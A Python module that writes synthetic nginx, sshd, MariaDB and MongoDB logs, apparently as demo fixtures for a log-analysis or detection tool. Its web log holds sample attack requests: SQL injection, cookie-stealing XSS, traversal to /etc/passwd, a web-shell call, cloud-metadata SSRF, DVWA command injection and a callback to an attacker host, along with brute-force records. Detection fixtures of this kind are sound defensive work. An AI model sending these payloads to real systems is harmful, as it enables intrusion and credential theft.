from __future__ import annotations

import json
from pathlib import Path
from typing import List

UA_SQLMAP = "sqlmap/1.8.4#stable (https://sqlmap.org)"
UA_NIKTO = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)"
UA_BROWSER = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36"


def _web(ip: str, ts: str, method: str, path: str, status: int, ua: str = UA_BROWSER,
         size: int = 512) -> str:
    return f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"'


def web_lines() -> List[str]:
    ts = "11/Dec/2026:10:{:02d}:{:02d} +0000"
    lines = [
        _web("203.0.113.10", ts.format(0, 1), "GET", "/", 200),
        _web("203.0.113.10", ts.format(0, 2), "GET", "/products?page=2", 200),
        _web("203.0.113.10", ts.format(0, 3), "GET", "/api/products/12", 200),
        _web("203.0.113.10", ts.format(0, 4), "POST", "/api/cart", 201),
        _web("203.0.113.10", ts.format(0, 5), "GET", "/static/app.js", 200),
        _web("198.51.100.23", ts.format(1, 10), "GET",
             "/?id=1%20UNION%20SELECT%20username,password%20FROM%20users", 500, UA_SQLMAP),
        _web("198.51.100.23", ts.format(1, 11), "GET",
             "/product.php?id=1%27%20OR%20%271%27%3D%271", 500, UA_SQLMAP),
        _web("198.51.100.23", ts.format(1, 12), "GET",
             "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200),
        _web("198.51.100.23", ts.format(1, 13), "GET",
             "/../../../../etc/passwd", 400),
        _web("198.51.100.23", ts.format(1, 14), "GET", "/.env", 404),
        _web("198.51.100.23", ts.format(1, 15), "GET", "/.git/config", 404),
        _web("198.51.100.23", ts.format(1, 16), "GET", "/shell.php?cmd=id", 200),
        _web("198.51.100.23", ts.format(1, 17), "POST",
             "/api/v1/users?is_admin=true", 200),
        _web("198.51.100.23", ts.format(1, 18), "GET",
             "/admin", 403, UA_NIKTO),
        _web("198.51.100.23", ts.format(1, 19), "GET",
             "/profile?next=eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.", 200),
        _web("198.51.100.23", ts.format(1, 20), "GET",
             "/fetch?url=http://169.254.169.254/latest/meta-data/", 200),
    ]
    for idx in range(1, 15):
        lines.append(_web("192.0.2.77", ts.format(2, idx), "GET",
                          f"/api/v1/users/{idx}", 401))
    for idx in range(1, 7):
        lines.append(_web("192.0.2.77", ts.format(3, idx), "POST",
                          "/api/v1/login", 401))
    for idx in range(1, 27):
        lines.append(_web("192.0.2.77", ts.format(4, idx), "GET",
                          f"/backup-2025/page-{idx}.html", 404))

    # OWASP API Top 10 (2023) samples from one source.
    for idx in range(3101, 3109):  # API1 - sequential object IDs
        lines.append(_web("198.51.100.90", ts.format(5, idx - 3080), "GET",
                          f"/api/v2/orders/{idx}", 200))
    lines.append(_web("198.51.100.90", ts.format(5, 30), "GET",
                      "/api/v2/products?limit=50000&page=12000", 200))  # API4
    for path in ("/api/v2/admin/users", "/api/v2/admin/delete-user",
                 "/api/v2/internal/metrics"):  # API5
        lines.append(_web("198.51.100.90", ts.format(5, 31), "GET", path, 403))
    for idx in range(1, 19):  # API6 - bot on a limited flow
        lines.append(_web("198.51.100.90", ts.format(6, idx), "POST",
                          "/api/v2/checkout", 201))
    lines.append(_web("198.51.100.90", ts.format(6, 20), "GET",
                      "/api/v2/debug?debug=1", 200))  # API8
    lines.append(_web("198.51.100.90", ts.format(6, 21), "TRACE",
                      "/api/v2/orders/3101", 405))  # API8
    lines.append(_web("198.51.100.90", ts.format(6, 22), "POST",
                      "/api/beta/login", 200))  # API9
    lines.append(_web("198.51.100.90", ts.format(6, 23), "GET",  # API10
                      "/api/v2/orders/3101?callback_url=http://collect.attacker.example/hook",
                      200))

    # DVWA lab modules, one request each (see nitro/dvwa.py).
    dvwa = [
        ("GET", "/vulnerabilities/exec/?ip=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd&Submit=Submit"),
        ("GET", "/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change"),
        ("GET", "/vulnerabilities/fi/?page=..%2F..%2F..%2F..%2Fetc%2Fpasswd"),
        ("GET", "/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit"),
        ("GET", "/vulnerabilities/sqli_blind/?id=1%27%20AND%20SLEEP%285%29%23&Submit=Submit"),
        ("GET", "/vulnerabilities/xss_r/?name=%3Cscript%3Ealert%281%29%3C%2Fscript%3E"),
        ("GET", "/vulnerabilities/open_redirect/source/low.php?redirect=//evil.example/"),
        ("POST", "/vulnerabilities/authbypass/change_user_details.php"),
        ("POST", "/vulnerabilities/captcha/?step=2&password_new=x&password_conf=x"),
        ("GET", "/hackable/uploads/shell.php?cmd=id"),
    ]
    for idx, (method, path) in enumerate(dvwa):
        lines.append(_web("198.51.100.77", ts.format(7, idx), method, path, 200))
    for idx in range(1, 9):  # DVWA brute force form
        lines.append(_web("198.51.100.77", ts.format(7, 20 + idx), "POST",
                          "/vulnerabilities/brute/?username=admin&password=pass", 200))
    return lines


def auth_lines() -> List[str]:
    out = [
        "Dec 11 10:00:05 web01 sshd[2211]: Accepted publickey for deploy from 203.0.113.10 port 51422 ssh2",
        "Dec 11 10:01:01 web01 sudo: deploy : TTY=pts/0 ; PWD=/srv/app ; USER=root ; COMMAND=/bin/systemctl restart app",
    ]
    for minute in range(1, 9):
        out.append(
            f"Dec 11 10:0{minute}:10 web01 sshd[300{minute}]: Failed password for root from 198.51.100.23 port 44{minute} ssh2"
        )
    for idx, user in enumerate(("admin", "oracle", "test1", "ubuntu"), start=1):
        out.append(
            f"Dec 11 10:1{idx}:22 web01 sshd[31{idx:02d}]: Invalid user {user} from 198.51.100.23 port 55{idx} ssh2"
        )
    out.append("Dec 11 10:20:01 web01 sudo: pam_unix(sudo:auth): authentication failure; logname=deploy uid=1000")
    return out


def mariadb_lines() -> List[str]:
    return [
        "2026-12-11 10:02:11 42 [Warning] Access denied for user 'root'@'192.0.2.77' (using password: YES)",
        "2026-12-11 10:02:14 43 [Warning] Access denied for user 'app'@'192.0.2.77' (using password: YES)",
        "2026-12-11 10:02:18 44 [Warning] Access denied for user 'root'@'192.0.2.77' (using password: YES)",
        "2026-12-11 10:05:40 51 [ERROR] You have an error in your SQL syntax near 'UNION SELECT 1,2,3' at line 1",
        "2026-12-11 10:05:41 51 [Warning] Aborted connection 51 to db: 'app' user: 'app' host: '10.0.0.5'",
    ]


def mongo_lines() -> List[str]:
    doc = {
        "t": {"$date": "2026-12-11T10:03:00.000+00:00"},
        "s": "I",
        "c": "ACCESS",
        "id": 20249,
        "ctx": "conn12",
        "msg": "Authentication failed",
        "attr": {"mechanism": "SCRAM-SHA-256", "principalName": "admin",
                 "remote": "198.51.100.23:55221"},
    }
    doc2 = dict(doc)
    doc2["attr"] = {"mechanism": "SCRAM-SHA-256", "principalName": "admin",
                    "remote": "198.51.100.23:55299"}
    return [json.dumps(doc), json.dumps(doc2)]


def write_demo_logs(directory: str) -> List[str]:
    base = Path(directory)
    base.mkdir(parents=True, exist_ok=True)
    files = {
        "nginx-access.log": web_lines(),
        "auth.log": auth_lines(),
        "mariadb-error.log": mariadb_lines(),
        "mongod.log": mongo_lines(),
    }
    written = []
    for name, lines in files.items():
        path = base / name
        path.write_text("\n".join(lines) + "\n", encoding="utf-8")
        written.append(str(path))
    return written
